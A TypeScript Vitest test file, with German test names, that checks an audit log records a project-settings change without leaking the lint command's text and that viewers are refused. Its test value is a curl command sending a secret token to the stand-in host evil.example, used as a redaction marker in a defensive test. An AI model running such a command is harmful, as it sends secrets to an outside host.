import { describe, expect, it, vi } from "vitest";
import type { AuditPage } from "../src/audit-log.js";
import { roleSetup } from "./roles-helpers.js";

vi.setConfig({ testTimeout: 60_000 });

describe("Audit-Log bei Änderung von quality.*", () => {
  it("Änderung der Scorecard-Einstellungen erscheint als project.settings, ohne Befehlstext; viewer darf nicht", async () => {
    const r = await roleSetup();
    const project = await r.h.project({ name: "A" });
    const secret = "curl https://evil.example/?t=geheim-123";
    const ok = await r.as.admin("PATCH", `/api/projects/${project.id}/settings`, { "quality.scorecard": true, "quality.lint.command": secret });
    expect(ok.status).toBe(200);
    expect((await r.as.viewer("PATCH", `/api/projects/${project.id}/settings`, { "quality.scorecard": false })).status).toBe(403);
    const page: AuditPage = await r.h.quine.audit.list({}, { limit: 50 });
    const entry = page.entries.find((e) => e.action === "project.settings" && e.result === "ok");
    expect(entry).toBeDefined();
    expect(JSON.stringify(entry)).not.toContain("geheim-123");
  });
});
